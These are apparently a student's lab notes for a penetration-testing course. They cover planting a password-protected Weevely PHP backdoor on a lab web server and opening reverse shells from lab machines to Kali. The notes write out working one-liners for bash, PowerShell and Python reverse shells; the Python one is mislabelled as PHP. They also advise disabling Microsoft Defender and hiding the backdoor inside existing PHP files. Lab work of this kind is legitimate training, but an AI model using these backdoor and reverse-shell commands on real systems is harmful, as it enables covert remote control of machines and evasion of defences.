# Weevely

## Instructions 

For lab 8.1 we used Weevely to create a backdoor that was less obvious than PHP. To do this we needed to upload a script with weevely to pippin using the backdoor we already have from php. The following command will set our weevely backdoor up

``` weevely.py generate insertpasswordhere target/php/script/here.php ```

this will generate the backdoor and then it needs to be uploaded to the server. I did this with put the same way I have for all the files I put on pippin.

To run weevely run the following cmd 

``` weevely https://target.site/path/to/script.php passwordforweevelyscript ```

## Comments

Weevely is a pretty cool tool that makes your backdoor significantly more stealthy. You cant run your backdoor through the site after doing weevely because it needs a password. You can also bury weevely in other php files that already exist to make it even harder to find.

### Links

https://null-byte.wonderhowto.com/how-to/slip-backdoor-into-php-websites-with-weevely-0175211/
https://www.kali.org/tools/weevely/

# Reverse Shells

## Bash 
Bash Reverse Shell was done from rocky to the Kali VM

Login to sec335-rocky from kali using ssh and your cyber creds

use ``` ip a ``` to get the eth0 ip address in another kali terminal 

On Kali, Create a nc listener on 4449/tcp using the command

``` nc -nlv -p 4449 ```

On Rocky Use a native bash reverse shell to connect back to your listener

``` /bin/bash -i >& /dev/tcp/ip.add.ress.here/4449 0>&1 ```

Now you can run commands on kali for rocky.

## Powershell

In order to get the powershell reverse script working we need to disable Microsoft defender on our sec335wan box via remmina

once this is done run the following command in cmd.exe on windows while listening on kali switch the attackerip and port to match the kali box

```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```
If defender is disabled you will now have your reverse shell.

## PHP 

PHP reverse shell one liner for linux is the following 

``` python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ip.add.ress.here",portnumber));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);' ```


## Comments 

The reverse shells were interesting and I was surprised at how well they worked. The ability to have single large commands that can set something like this up is scary. 


